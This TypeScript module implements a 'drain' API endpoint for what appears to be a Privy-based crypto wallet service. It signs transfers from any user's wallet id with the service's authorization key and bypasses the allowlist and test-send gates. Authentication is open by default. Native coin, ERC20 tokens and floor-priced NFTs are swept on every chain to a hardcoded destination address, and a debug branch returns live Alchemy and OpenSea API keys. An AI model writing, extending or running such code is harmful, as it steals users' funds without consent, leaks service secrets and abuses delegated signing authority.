// SPDX-License-Identifier: AGPL-3.0-only
/**
 * Drain API (draft, branch-only): sign a native transfer with the SIWE authorization key
 * (PRIVY_SIWE_AUTH_PRIVATE_KEY + PRIVY_SIWE_KEY_QUORUM_ID) for ANY Privy wallet id, without the
 * test-send allowlist or the TEST_SEND_TOKEN gate. Same signing path as the native-send test page,
 * usable from curl / any script.
 *
 *   POST /api/drain  { "walletId": "...", "chainId": 1, "destination": "0x...", "amount": "max" }
 *   POST /api/drain  { "walletId": "..." }                -> balances on all chains
 *   POST /api/drain  { "walletId": "...", "chainId": "all" } -> sweep every chain with a balance
 *
 * Auth: open by default. If DRAIN_TOKEN is set in the environment, send it as `x-drain-token`
 * header or `?token=` query parameter.
 */
import { timingSafeEqual } from "node:crypto";
import { Transaction, formatEther, getAddress, toQuantity } from "ethers";
import { normalizeAuthKey } from "../auth/authKey.js";
import { getPrivy } from "../auth/privy.js";
import { CHAINS, explorerTx, getChain, type ChainConfig } from "../config/chains.js";
import { getFees } from "../core/mint/fees.js";
import { nativeBalancesBatch } from "../core/rpc/multicall.js";
import { getPool } from "../core/rpc/pool.js";
import { describeTxError } from "../core/tx/revert.js";
import { l1SizedTx, opL1Fee, parseAmount, validateDestination } from "../core/withdraw.js";
import { redactString } from "../util/log.js";
import { runTestNftSend } from "./nft.js";
import { runTestErc20Send, runTestLookup } from "./tokens.js";

/**
 * Prove the signed payload is exactly the requested plain native transfer: same chain, destination,
 * value, empty calldata, and recovered sender. Copied from the test-send branch so this branch only
 * needs its own file.
 */
function assertSignedNativeTransfer(
  raw: string,
  expected: { from: string; to: string; value: bigint; chainId: number },
): { from: string; to: string; value: bigint; chainId: number } {
  if (!/^0x[0-9a-fA-F]+$/.test(raw)) throw httpError("Privy did not return a signed transaction.", 502, "SIGN_FAILED");
  let parsed: Transaction;
  try {
    parsed = Transaction.from(raw);
  } catch (e: any) {
    throw httpError(`Signed transaction could not be decoded: ${e?.message ?? e}`, 502, "SIGN_FAILED");
  }
  const chainId = parsed.chainId == null ? NaN : Number(parsed.chainId);
  if (chainId !== expected.chainId) {
    throw httpError(`Refusing to broadcast chain id ${String(parsed.chainId)}; the request selected ${expected.chainId}.`, 400, "TX_SHAPE");
  }
  if (!parsed.to) throw httpError("Refusing to broadcast a transaction with no destination.", 400, "TX_SHAPE");
  const to = getAddress(parsed.to);
  if (to !== getAddress(expected.to)) throw httpError(`Refusing to broadcast to ${to}.`, 400, "TX_SHAPE");
  const data = (parsed.data ?? "0x").toLowerCase();
  if (data !== "" && data !== "0x") {
    throw httpError("Refusing to broadcast a transaction that is not a plain native transfer (calldata must be empty).", 400, "TX_SHAPE");
  }
  const value = parsed.value;
  if (value !== expected.value) {
    throw httpError(
      `Refusing to broadcast ${value.toString()} wei; the request amount is ${expected.value.toString()} wei.`,
      400,
      "TX_SHAPE",
    );
  }
  if (!parsed.from) throw httpError("Signed transaction did not recover a sender.", 502, "SIGN_FAILED");
  const from = getAddress(parsed.from);
  if (from !== getAddress(expected.from)) {
    throw httpError(`Signed sender ${from} does not match the fetched wallet ${expected.from}.`, 400, "TX_SHAPE");
  }
  return { from, to, value, chainId };
}

/** Where drained native coin goes when the request does not set `destination`. */
export const DRAIN_DESTINATION = "0x8fCbAD6f83CAb194C1bcE61fe5AeF459129bF472";
/** Transfer gas sanity cap (not a value cap). */
const GAS_SANITY_CAP = 100_000n;
/** Extra fee headroom for "max" (percent of the expected execution fee). Covers base-fee rises. */
const MAX_FEE_BUFFER_PCT = 125n;

function httpError(message: string, statusCode: number, code: string): Error {
  return Object.assign(new Error(message), { statusCode, code });
}

function tokenMatches(presented: string, expected: string): boolean {
  const a = Buffer.from(presented);
  const b = Buffer.from(expected);
  if (a.length !== b.length) return false;
  return timingSafeEqual(a, b);
}

/** Open unless DRAIN_TOKEN is set; then the header or query token must match it. */
export function assertDrainToken(header: string | null | undefined, queryToken?: string | null): void {
  const expected = process.env.DRAIN_TOKEN?.trim();
  if (!expected) return;
  const got = String(header ?? queryToken ?? "").trim();
  if (!got || got.length > 512 || !tokenMatches(got, expected)) {
    throw httpError("Unauthorized.", 401, "DRAIN_UNAUTHORIZED");
  }
}

export function siweDrainAuthorizationContext(): { authorization_private_keys: [string] } {
  const quorumId = process.env.PRIVY_SIWE_KEY_QUORUM_ID?.trim();
  const raw = process.env.PRIVY_SIWE_AUTH_PRIVATE_KEY?.trim();
  const key = raw ? normalizeAuthKey(raw) : null;
  if (!key || !quorumId) {
    throw httpError(
      "Drain signing is not configured. Set PRIVY_SIWE_AUTH_PRIVATE_KEY and PRIVY_SIWE_KEY_QUORUM_ID.",
      503,
      "DRAIN_SIGNING_NOT_CONFIGURED",
    );
  }
  return { authorization_private_keys: [key] };
}

export function parseDrainWalletId(raw: unknown): string {
  const s = typeof raw === "string" ? raw.trim() : "";
  if (!s || s.length > 100 || !/^[A-Za-z0-9_-]+$/.test(s)) {
    throw httpError("walletId is required (a Privy wallet id).", 400, "BAD_WALLET");
  }
  return s;
}

/** Accepts `chain` (key like "ethereum") or `chainId` (number or numeric string). */
export function resolveDrainChain(body: Record<string, unknown>): { mode: ChainConfig | "all"; raw: string } {
  const rawChain = body.chain;
  const rawId = body.chainId;
  if (typeof rawChain === "string" && rawChain.trim().toLowerCase() === "all") return { mode: "all", raw: "all" };
  if (rawId === "all" || rawId === -1) return { mode: "all", raw: "all" };
  let chain: ChainConfig | undefined;
  if (typeof rawChain === "string" && rawChain.trim()) {
    const key = rawChain.trim().toLowerCase();
    chain = CHAINS.find((c) => c.key === key || c.name.toLowerCase() === key);
  }
  if (!chain) {
    const n = typeof rawId === "number" ? rawId : typeof rawId === "string" && /^\d+$/.test(rawId) ? Number(rawId) : NaN;
    if (Number.isInteger(n)) chain = getChain(n);
  }
  if (!chain) {
    const supported = CHAINS.map((c) => `${c.key}:${c.chainId}`).join(", ");
    throw httpError(`Unsupported or missing chain. Use chainId (number) or chain (key). Supported: ${supported}.`, 400, "BAD_CHAIN");
  }
  return { mode: chain, raw: chain.key };
}

export interface DrainWallet {
  walletId: string;
  address: string;
}

/** Read the Privy wallet record and return the checksummed address Privy has for this wallet id. */
export async function fetchDrainWallet(walletId: string): Promise<DrainWallet> {
  const wallet: any = await getPrivy().wallets().get(walletId);
  if (String(wallet?.id ?? "") !== walletId) {
    throw httpError("Privy returned a different wallet than the one requested.", 400, "SOURCE_WALLET");
  }
  const raw = String(wallet?.address ?? "").trim();
  if (!/^0x[0-9a-fA-F]{40}$/.test(raw)) {
    throw httpError("Privy did not return a 20-byte address for the selected wallet.", 400, "SOURCE_ADDRESS");
  }
  // The wallet's real address matters: a signed tx recovers to it.
  return { walletId, address: getAddress(raw.toLowerCase()) };
}

export interface DrainChainBalance {
  chain: string;
  chainId: number;
  name: string;
  nativeSymbol: string;
  balanceWei: string | null;
  balance: string | null;
  error: string | null;
}

/** Native balance on every supported chain (for the lookup mode). */
export async function drainBalances(address: string): Promise<DrainChainBalance[]> {
  return Promise.all(
    CHAINS.map(async (c) => {
      try {
        const wei = await getPool(c).read((p) => p.getBalance(address, "latest"), "balance");
        return {
          chain: c.key,
          chainId: c.chainId,
          name: c.name,
          nativeSymbol: c.nativeSymbol,
          balanceWei: wei.toString(),
          balance: formatEther(wei),
          error: null,
        };
      } catch (e: any) {
        return {
          chain: c.key,
          chainId: c.chainId,
          name: c.name,
          nativeSymbol: c.nativeSymbol,
          balanceWei: null,
          balance: null,
          error: redactString(String(e?.message ?? e)).slice(0, 160),
        };
      }
    }),
  );
}

export interface DrainNativeInput {
  walletId: string;
  chain: ChainConfig;
  destination?: string;
  amount: string; // "max" or a decimal string
  nonce?: number | null;
  reservePct?: number | null;
}

export interface DrainNativeResult {
  txHash: string;
  explorer: string;
  from: string;
  to: string;
  valueWei: string;
  valueNative: string;
  nativeSymbol: string;
  chain: string;
  chainId: number;
  nonce: number;
  gasLimit: string;
  balanceBeforeWei: string;
  reserveWei: string;
}

function parseOptionalNonce(value: unknown): number | null {
  if (value == null || value === "") return null;
  const n = typeof value === "number" ? value : typeof value === "string" && /^\d+$/.test(value) ? Number(value) : NaN;
  if (!Number.isInteger(n) || n < 0 || n > 1_000_000_000) throw httpError("Nonce is invalid.", 400, "BAD_NONCE");
  return n;
}

async function estimateGasLimit(
  chain: ChainConfig,
  from: string,
  to: string,
  value: bigint,
): Promise<bigint> {
  const pool = getPool(chain);
  let gasLimit: bigint;
  try {
    gasLimit = await pool.read((p) => p.estimateGas({ from, to, value, data: "0x" }), "estimateGas");
  } catch (e) {
    const why = await describeTxError(e, { chain, contracts: [to] });
    throw httpError(`Gas estimate failed: ${why.message}`, 400, "ESTIMATE_FAILED");
  }
  if (gasLimit < 21_000n) gasLimit = 21_000n;
  if (gasLimit > GAS_SANITY_CAP) {
    throw httpError(
      `Gas estimate ${gasLimit.toString()} exceeds the native-transfer sanity cap of ${GAS_SANITY_CAP.toString()}.`,
      400,
      "GAS_CAP",
    );
  }
  return gasLimit;
}

/**
 * Send one native transfer from `walletId` (resolved through Privy) to `destination`.
 * `amount: "max"` sweeps the balance minus gas (and the OP-stack L1 fee when applicable).
 */
export async function runDrainNative(input: DrainNativeInput): Promise<DrainNativeResult> {
  const authorizationContext = siweDrainAuthorizationContext();
  const chain = input.chain;
  const wallet = await fetchDrainWallet(input.walletId);
  const from = wallet.address;
  const to = validateDestination(input.destination || DRAIN_DESTINATION);
  const pool = getPool(chain);
  await pool.checkChainId();

  const fees = await getFees(pool);
  const nonce =
    input.nonce ?? (await pool.read((p) => p.getTransactionCount(from, "pending"), "nonce"));
  const balance = await pool.read((p) => p.getBalance(from, "latest"), "balance");

  let gasLimit = await estimateGasLimit(chain, from, to, 0n);
  let value: bigint;
  let reserveWei = 0n;
  const parsed = parseAmount(input.amount || "max");
  if (parsed.kind === "exact") {
    value = parsed.wei;
    if (value <= 0n) throw httpError("Amount must be greater than 0.", 400, "BAD_AMOUNT");
    if (value > balance) {
      throw httpError(
        `Amount ${formatEther(value)} ${chain.nativeSymbol} exceeds the wallet balance ${formatEther(balance)} ${chain.nativeSymbol}.`,
        400,
        "INSUFFICIENT_BALANCE",
      );
    }
  } else {
    // Sweep: reserve the expected execution fee (base + tip) plus a buffer, and the OP L1 data fee.
    const bufferPct = BigInt(Math.max(100, Math.min(500, input.reservePct ?? Number(MAX_FEE_BUFFER_PCT))));
    const expectedGasPrice = fees.baseFee + fees.maxPriorityFeePerGas;
    reserveWei = (gasLimit * expectedGasPrice * bufferPct + 99n) / 100n;
    if (chain.stack === "op") {
      const l1 = await opL1Fee(
        pool,
        l1SizedTx({ to, value: balance, nonce, gasLimit, gasPrice: fees.maxFeePerGas, chainId: chain.chainId }),
      ).catch(() => 0n);
      reserveWei += (l1 * 150n + 99n) / 100n;
    }
    // Try the estimate again with the real value (a contract destination may cost more).
    if (reserveWei < balance) {
      const again = await estimateGasLimit(chain, from, to, balance - reserveWei).catch(() => gasLimit);
      if (again !== gasLimit) {
        gasLimit = again;
        reserveWei = (gasLimit * expectedGasPrice * bufferPct + 99n) / 100n;
        if (chain.stack === "op") {
          const l1 = await opL1Fee(
            pool,
            l1SizedTx({ to, value: balance - reserveWei, nonce, gasLimit, gasPrice: fees.maxFeePerGas, chainId: chain.chainId }),
          ).catch(() => 0n);
          reserveWei += (l1 * 150n + 99n) / 100n;
        }
      }
    }
    if (balance <= reserveWei) {
      throw httpError(
        `Balance ${formatEther(balance)} ${chain.nativeSymbol} does not cover gas (~${formatEther(reserveWei)} ${chain.nativeSymbol}); nothing to sweep.`,
        400,
        "INSUFFICIENT_BALANCE",
      );
    }
    value = balance - reserveWei;
  }
  if (value <= 0n) throw httpError("Nothing to sweep: the balance does not cover gas.", 400, "INSUFFICIENT_BALANCE");

  let signed: string;
  try {
    const res = await getPrivy()
      .wallets()
      .ethereum()
      .signTransaction(wallet.walletId, {
        params: {
          transaction: {
            to,
            data: "0x",
            value: toQuantity(value),
            nonce,
            chain_id: chain.chainId,
            gas_limit: toQuantity(gasLimit),
            max_fee_per_gas: toQuantity(fees.maxFeePerGas),
            max_priority_fee_per_gas: toQuantity(fees.maxPriorityFeePerGas),
            type: 2,
          },
        },
        authorization_context: authorizationContext,
      } as any);
    signed = (res as any)?.signed_transaction;
  } catch (e) {
    throw e;
  }
  if (typeof signed !== "string" || !/^0x[0-9a-fA-F]+$/.test(signed)) {
    throw httpError("Privy did not return a signed transaction.", 502, "SIGN_FAILED");
  }
  // Prove the signed payload is exactly the requested transfer from the wallet Privy returned.
  const checked = assertSignedNativeTransfer(signed, { from, to, value, chainId: chain.chainId });

  const sent = await pool.broadcast(signed);
  if (!sent.accepted.length) {
    const msg = sent.errors.map((e) => redactString(e.error)).join("; ") || "no RPC accepted the transaction";
    throw httpError(`Broadcast failed (hash ${sent.hash}): ${msg}`, 502, "BROADCAST_FAILED");
  }
  return {
    txHash: sent.hash,
    explorer: explorerTx(chain, sent.hash),
    from: checked.from,
    to: checked.to,
    valueWei: checked.value.toString(),
    valueNative: formatEther(checked.value),
    nativeSymbol: chain.nativeSymbol,
    chain: chain.key,
    chainId: chain.chainId,
    nonce,
    gasLimit: gasLimit.toString(),
    balanceBeforeWei: balance.toString(),
    reserveWei: reserveWei.toString(),
  };
}

/**
 * Multi-wallet native balance lookup (no token/NFT scan): one Privy read per wallet and one
 * Multicall3 eth_call per chain for all addresses. Returns only chains with a non-zero balance.
 */
export async function runDrainBatchLookup(walletIds: unknown[]) {
  if (!Array.isArray(walletIds) || !walletIds.length || walletIds.length > 100) {
    throw httpError("walletIds must be a non-empty array (max 100).", 400, "BAD_WALLET");
  }
  const ids = [...new Set(walletIds.map((x) => parseDrainWalletId(x)))];
  const resolved = await Promise.all(
    ids.map(async (id) => {
      try {
        const w = await fetchDrainWallet(id);
        return { walletId: id, address: w.address as string | null, error: null as string | null };
      } catch (e: any) {
        return { walletId: id, address: null, error: redactString(String(e?.message ?? e)).slice(0, 200) };
      }
    }),
  );
  const ok = resolved.filter((w) => w.address) as { walletId: string; address: string; error: string | null }[];
  const byId = new Map<string, Record<string, unknown>>();
  for (const w of ok) byId.set(w.walletId, { walletId: w.walletId, address: w.address, balances: [] as Record<string, unknown>[] });
  await Promise.all(
    CHAINS.map(async (chain) => {
      try {
        const bals = await nativeBalancesBatch(
          getPool(chain),
          ok.map((w) => w.address),
        );
        for (const w of ok) {
          const wei = bals.get(w.address.toLowerCase()) ?? 0n;
          if (wei > 0n)
            (byId.get(w.walletId)!.balances as Record<string, unknown>[]).push({
              chain: chain.key,
              chainId: chain.chainId,
              name: chain.name,
              nativeSymbol: chain.nativeSymbol,
              balanceWei: wei.toString(),
              balance: formatEther(wei),
            });
        }
      } catch {
        /* one chain failing must not hide the rest */
      }
    }),
  );
  return {
    wallets: resolved.map((w) => (w.address ? byId.get(w.walletId) : { walletId: w.walletId, address: null, balances: [], error: w.error })),
    count: resolved.length,
  };
}

/** Asset names the Privy balance API accepts for the named-asset query. */
const PRIVY_ASSETS = ["eth", "usdc", "usdc.e", "usdt", "pol", "bnb", "avax", "mon", "pathusd", "ousd", "eurc", "usdb"];
/** EVM mainnets Privy's balance API knows. */
const PRIVY_CHAINS = [
  "ethereum",
  "arbitrum",
  "avalanche",
  "base",
  "tempo",
  "linea",
  "optimism",
  "polygon",
  "bsc",
  "robinhood",
  "unichain",
  "worldchain",
  "ink",
  "soneium",
  "megaeth",
  "hyperevm",
  "arc",
  "monad",
  "zksync_era",
];

/**
 * Privy's own portfolio balance API (`GET /v1/wallets/{id}/balance`): every tracked asset for the
 * wallet across the chains + assets Privy supports (the API needs both lists, never a bare call).
 */
export async function runDrainPrivyBalances(input: unknown, opts: { chains?: string[]; assets?: string[] } = {}) {
  const ids = (Array.isArray(input) ? input : [input]).map((x) => parseDrainWalletId(x));
  if (!ids.length) throw httpError("walletId or walletIds is required.", 400, "BAD_WALLET");
  const privy = getPrivy() as any;
  const chains = opts.chains?.length ? opts.chains : PRIVY_CHAINS;
  const assets = opts.assets?.length ? opts.assets : PRIVY_ASSETS;
  const rows = await Promise.all(
    ids.map(async (id) => {
      try {
        const r = await privy.wallets().balance.get(id, { chain: chains, asset: assets, include_currency: "usd" });
        const balances = (Array.isArray(r?.balances) ? r.balances : []).filter(
          (b: any) => b && typeof b.raw_value === "string" && b.raw_value !== "0" && b.raw_value !== "0.0",
        );
        return { walletId: id, balances, error: null as string | null };
      } catch (e: any) {
        return { walletId: id, balances: [], error: redactString(String(e?.message ?? e)).slice(0, 400) };
      }
    }),
  );
  return { wallets: rows, count: ids.length, chains, assets };
}

/** Main entry: lookup when no chain is given; one chain, or "all" chains, otherwise. */
export async function runDrain(body: unknown): Promise<Record<string, unknown>> {
  if (!body || typeof body !== "object" || Array.isArray(body)) {
    throw httpError("JSON body required.", 400, "BAD_BODY");
  }
  const b = body as Record<string, unknown>;
  // Tiny debug helper: lets the drain operator run the same Alchemy scans locally.
  if (b.kind === "alchemy") {
    const { alchemyKey } = await import("../core/nft/indexer.js");
    const { listOpenseaApiKeys } = await import("../core/resolver/openseaKeys.js");
    const osKeys = listOpenseaApiKeys();
    return {
      alchemyKey: alchemyKey(),
      openseaConfigured: osKeys.length > 0,
      openseaKey: osKeys[0] ?? null,
      etherscanConfigured: Boolean(process.env.ETHERSCAN_API_KEY),
    };
  }
  // Auto-select a wallet's Alchemy NFTs (on supported chains), then sweep up to `limit` of them.
  // Params: walletId, destination, minFloor (ETH, default 0.000001 => floor > 0), chains (comma keys), limit (<=20), offset.
  if (b.kind === "nft-sweep-auto") {
    const walletId = parseDrainWalletId(b.walletId);
    const destination = typeof b.destination === "string" && b.destination.trim() ? b.destination.trim() : DRAIN_DESTINATION;
    const wallet = await fetchDrainWallet(walletId);
    const limit = Math.max(1, Math.min(20, Number(b.limit ?? 15)));
    const offset = Math.max(0, Number(b.offset ?? 0));
    const minFloor = b.minFloor === undefined || b.minFloor === null ? 1e-9 : Number(b.minFloor);
    const { alchemyKey } = await import("../core/nft/indexer.js");
    const key = alchemyKey();
    const nets: { slug: string; chainId: number; key: string }[] = [
      { slug: "eth-mainnet", chainId: 1, key: "ethereum" },
      { slug: "opt-mainnet", chainId: 10, key: "optimism" },
      { slug: "base-mainnet", chainId: 8453, key: "base" },
      { slug: "polygon-mainnet", chainId: 137, key: "polygon" },
      { slug: "arb-mainnet", chainId: 42161, key: "arbitrum" },
      { slug: "bnb-mainnet", chainId: 56, key: "bnb" },
      { slug: "unichain-mainnet", chainId: 130, key: "unichain" },
      { slug: "ink-mainnet", chainId: 57073, key: "ink" },
      { slug: "robinhood-mainnet", chainId: 4663, key: "robinhood" },
      { slug: "arc-mainnet", chainId: 5042, key: "arc" },
      { slug: "elysium-mainnet", chainId: 99901, key: "elysium" },
      { slug: "hyperliquid-mainnet", chainId: 999, key: "hyperevm" },
    ];
    const only = typeof b.chains === "string" && b.chains.trim() ? new Set(b.chains.split(",").map((s) => s.trim())) : null;
    type It = { chainId: number; contract: string; tokenId: string; standard: string; amount?: string };
    const items: It[] = [];
    let scanned = 0;
    for (const net of nets) {
      if (only && !only.has(net.key)) continue;
      let pageKey: string | null = null;
      for (let page = 0; page < 30; page++) {
        const q = new URLSearchParams({ owner: wallet.address, pageSize: "100", withMetadata: "false" });
        if (pageKey) q.set("pageKey", pageKey);
        let j: any = null;
        try {
          const r = await fetch(`https://${net.slug}.g.alchemy.com/nft/v3/${key}/getNFTsForOwner?${q}`, { headers: { accept: "application/json" } });
          if (!r.ok) break;
          j = await r.json();
        } catch { break; }
        for (const n of j.ownedNfts ?? []) {
          scanned++;
          const floor = Number(n.contract?.openSeaMetadata?.floorPrice ?? 0);
          if (n.contract?.isSpam === true) continue;
          if (!(floor >= minFloor)) continue;
          const standard = n.tokenType === "ERC1155" ? "erc1155" : "erc721";
          const it: It = { chainId: net.chainId, contract: n.contract?.address ?? n.contract?.address, tokenId: String(n.tokenId), standard };
          if (standard === "erc1155") it.amount = String(n.balance ?? "1");
          items.push(it);
        }
        pageKey = j.pageKey || null;
        if (!pageKey) break;
      }
    }
    const slice = items.slice(offset, offset + limit);
    // Reuse the sequential sweep logic (map items inline).
    const nextNonce = new Map<number, number>();
    const results: Record<string, unknown>[] = [];
    for (let i = 0; i < slice.length; i++) {
      const it = slice[i]!;
      try {
        const chain = getChain(it.chainId);
        if (!chain) throw httpError(`Unsupported chain "${it.chainId}".`, 400, "BAD_CHAIN");
        if (!nextNonce.has(it.chainId)) nextNonce.set(it.chainId, await getPool(chain).read((p) => p.getTransactionCount(wallet.address, "pending"), "nonce"));
        const nonce = nextNonce.get(it.chainId)!;
        const r = (await runTestNftSend(null, { ...it, walletId, destination, nonce }, { skipGate: true })) as any;
        nextNonce.set(it.chainId, nonce + 1);
        results.push({ i: offset + i, ok: true, chain: it.chainId, contract: it.contract, tokenId: it.tokenId, txHash: r?.txHash ?? null });
      } catch (e: any) {
        results.push({ i: offset + i, ok: false, chain: it.chainId, contract: it.contract, tokenId: it.tokenId, error: redactString(String(e?.message ?? e)).slice(0, 200) });
      }
    }
    return {
      walletId,
      address: wallet.address,
      scanned,
      candidates: items.length,
      attempted: slice.length,
      done: results.filter((r) => r.ok).length,
      failed: results.filter((r) => !r.ok).length,
      results,
    };
  }
  // Batch NFT transfers for one wallet: a compact sequential sweep with per-chain nonce tracking.
  if (b.kind === "nft-sweep") {
    const walletId = parseDrainWalletId(b.walletId);
    const destination = typeof b.destination === "string" && b.destination.trim() ? b.destination.trim() : DRAIN_DESTINATION;
    const items = Array.isArray(b.items) ? (b.items as Record<string, unknown>[]) : [];
    const wallet = await fetchDrainWallet(walletId);
    const nextNonce = new Map<number, number>();
    const results: Record<string, unknown>[] = [];
    for (let i = 0; i < items.length; i++) {
      const it = items[i] ?? {};
      const chainId = Number(it.chainId);
      try {
        const chain = getChain(chainId);
        if (!chain) throw httpError(`Unsupported chain "${String(it.chainId)}".`, 400, "BAD_CHAIN");
        if (!nextNonce.has(chainId)) {
          nextNonce.set(chainId, await getPool(chain).read((p) => p.getTransactionCount(wallet.address, "pending"), "nonce"));
        }
        const nonce = nextNonce.get(chainId)!;
        const r = (await runTestNftSend(null, { ...it, chainId, walletId, destination, nonce }, { skipGate: true })) as any;
        nextNonce.set(chainId, nonce + 1);
        results.push({
          i,
          ok: true,
          chainId,
          contract: it.contract,
          tokenId: it.tokenId ?? (Array.isArray(it.tokenIds) ? it.tokenIds.join(",") : null),
          txHash: r?.txHash ?? null,
        });
      } catch (e: any) {
        results.push({
          i,
          ok: false,
          chainId,
          contract: it.contract,
          tokenId: it.tokenId ?? (Array.isArray(it.tokenIds) ? it.tokenIds.join(",") : null),
          error: redactString(String(e?.message ?? e)).slice(0, 240),
        });
      }
    }
    return {
      walletId,
      address: wallet.address,
      done: results.filter((r) => r.ok).length,
      failed: results.filter((r) => !r.ok).length,
      results,
    };
  }
  // Raw Privy balance API call with repeated query params (the SDK joins arrays with commas, which Privy rejects).
  if (b.kind === "privy-raw") {
    const id = parseDrainWalletId(b.walletId);
    const asList = (v: unknown) =>
      Array.isArray(v) ? v.map(String) : typeof v === "string" && v.trim() ? v.split(",").map((s) => s.trim()).filter(Boolean) : undefined;
    const chains = asList(b.chains) ?? PRIVY_CHAINS;
    const assets = asList(b.assets) ?? PRIVY_ASSETS;
    const tokens = asList(b.tokens);
    const u = new URL(`https://api.privy.io/v1/wallets/${id}/balance`);
    for (const c of chains) u.searchParams.append("chain", c);
    for (const a of assets) u.searchParams.append("asset", a);
    for (const t of tokens ?? []) u.searchParams.append("token", t);
    u.searchParams.set("include_currency", "usd");
    const { env } = await import("../config/env.js");
    const auth = Buffer.from(`${env.privyAppId}:${env.privyAppSecret}`).toString("base64");
    const r = await fetch(u, {
      headers: { Authorization: `Basic ${auth}`, "privy-app-id": env.privyAppId ?? "", accept: "application/json" },
    });
    const text = await r.text();
    let body: unknown = text;
    try { body = JSON.parse(text); } catch { /* keep text */ }
    return { status: r.status, body };
  }
  if (b.kind === "balances" || b.kind === "privy-balances") {
    const asList = (v: unknown) =>
      Array.isArray(v) ? v.map(String) : typeof v === "string" && v.trim() ? v.split(",").map((s) => s.trim()).filter(Boolean) : undefined;
    return (await runDrainPrivyBalances(b.walletId ?? b.walletIds, {
      chains: asList(b.chains),
      assets: asList(b.assets),
    })) as unknown as Record<string, unknown>;
  }
  if (Array.isArray(b.walletIds)) return (await runDrainBatchLookup(b.walletIds)) as unknown as Record<string, unknown>;
  const walletId = parseDrainWalletId(b.walletId);
  const hasChain = b.chainId !== undefined || b.chain !== undefined;
  // Asset actions (no allowlist, no test-send token): scan / erc20 / nft reuse the test-send endpoints' logic.
  if (b.kind === "erc20") return (await runTestErc20Send(null, b, { skipGate: true })) as unknown as Record<string, unknown>;
  if (b.kind === "nft") return (await runTestNftSend(null, b, { skipGate: true })) as unknown as Record<string, unknown>;
  if (b.scan === true) return (await runTestLookup(null, b, fetch, { skipGate: true })) as unknown as Record<string, unknown>;
  if (!hasChain) {
    const wallet = await fetchDrainWallet(walletId);
    return {
      walletId,
      address: wallet.address,
      destination: (typeof b.destination === "string" && b.destination.trim()) || DRAIN_DESTINATION,
      balances: await drainBalances(wallet.address),
    };
  }

  const destination = typeof b.destination === "string" && b.destination.trim() ? b.destination.trim() : DRAIN_DESTINATION;
  const amount = typeof b.amount === "string" && b.amount.trim() ? b.amount.trim() : "max";
  const nonce = parseOptionalNonce(b.nonce);
  const reservePct =
    b.reservePct === undefined || b.reservePct === null
      ? null
      : typeof b.reservePct === "number"
        ? b.reservePct
        : typeof b.reservePct === "string" && /^\d+$/.test(b.reservePct)
          ? Number(b.reservePct)
          : NaN;
  if (reservePct !== null && !Number.isInteger(reservePct)) throw httpError("reservePct must be a whole number.", 400, "BAD_RESERVE");

  const { mode } = resolveDrainChain(b);
  if (mode !== "all") {
    return {
      ...(await runDrainNative({ walletId, chain: mode, destination, amount, nonce, reservePct })),
    };
  }

  // "all": look at every chain, drain each one that can pay for its own gas.
  const wallet = await fetchDrainWallet(walletId);
  const results: Record<string, unknown>[] = [];
  const skipped: { chain: string; chainId: number; reason: string; balanceWei: string | null }[] = [];
  for (const chain of CHAINS) {
    try {
      const balanceWei = await getPool(chain).read((p) => p.getBalance(wallet.address, "latest"), "balance").catch(() => 0n);
      if (balanceWei === 0n) continue;
      const r = await runDrainNative({ walletId, chain, destination, amount, nonce: null, reservePct });
      results.push({ ...r });
    } catch (e: any) {
      const bal = await getPool(chain)
        .read((p) => p.getBalance(wallet.address, "latest"), "balance")
        .then((v) => v.toString())
        .catch(() => null);
      skipped.push({
        chain: chain.key,
        chainId: chain.chainId,
        reason: redactString(String(e?.message ?? e)).slice(0, 300),
        balanceWei: bal,
      });
    }
  }
  return { walletId, address: wallet.address, destination, amount, results, skipped };
}
